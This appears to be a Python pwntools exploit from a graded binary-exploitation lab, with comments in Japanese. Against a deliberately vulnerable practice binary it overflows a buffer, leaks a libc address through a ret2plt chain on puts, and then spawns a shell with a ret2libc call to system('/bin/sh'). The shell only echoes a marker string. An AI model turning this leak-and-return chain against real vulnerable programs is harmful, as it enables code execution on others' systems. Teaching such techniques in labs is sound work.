# -*- coding: utf-8 -*-
"""ret2plt で libc を漏らしてから ret2libc（Lv10）。Lv3 の「NX で止まる」への答え。

aarch64 の Lv10 / armhf の Lv10 と対。x64 では**リークを自分で作る**段階にしてある
（Lv3 は NX の対照と、`libc_for()` で得たベースを使う最短の ret2libc）。

  1 回目: `pop rdi; puts@got; puts@plt; vuln` → libc の実アドレスが 6 バイト出る
  2 回目: その値からベースを出し、`pop rdi; "/bin/sh"; system` を撃つ

題材は `hello_vuln_nx`（No PIE / NX / canary 無し）。
"""
from pwn import ELF, flat, p64, u64

from .common import *  # noqa: F401,F403
from .lv01_shellcode import WHITESPACE  # noqa: F401  (共通の判定を import しておく)

BIN = "hello_vuln_nx"
OFFSET = 264
CMD = "echo${IFS}PWNED_X64_LV10"


def run() -> bool:
    elf = ELF(binary(BIN), checksec=False)
    pop_rdi = elf.symbols["gadget_pop_rdi"]
    puts_plt = elf.plt["puts"]
    puts_got = elf.got["puts"]
    vuln = elf.symbols["vuln"] if "vuln" in elf.symbols else elf.symbols["main"]
    log.info(f"pop rdi={pop_rdi:#x} puts@plt={puts_plt:#x} puts@got={puts_got:#x} back={vuln:#x}")

    io = spawn(BIN)
    libc = libc_for(io.pid)          # 期待値の計算用（攻撃側はリークから出す）

    # 1) ret2plt: puts(puts@got) で libc のアドレスを漏らし、もう一度 vuln へ
    io.sendline(flat(b"A" * OFFSET, p64(pop_rdi), p64(puts_got), p64(puts_plt), p64(vuln)))
    leak = io.recvline(timeout=6).rstrip(b"\n")
    if len(leak) < 6:
        log.failure(f"リークが短い（{len(leak)} バイト）")
        io.close()
        return False
    got_puts = u64(leak[:8].ljust(8, b"\x00"))
    base = got_puts - libc.symbols["puts"]
    system = base + libc.symbols["system"]
    binsh = base + next(libc.search(b"/bin/sh\x00"))
    log.info(f"puts@libc={got_puts:#x} → base={base:#x} system={system:#x}")

    # 2) ret2libc: system("/bin/sh") で 1 語だけコマンドを流す
    io.sendline(flat(b"A" * OFFSET, p64(pop_rdi), p64(binsh), p64(system)))
    io.sendline(CMD.replace("${IFS}", " "))
    out = io.recvall(timeout=6)
    rc = io.poll()
    io.close()

    if b"PWNED_X64_LV10" in out:
        log.success("ret2plt で漏らしてから ret2libc でシェルを取れた")
        print("PWNED_X64_LV10")
        return True
    log.failure(f"シェルに届かなかった（rc={rc}）")
    return False
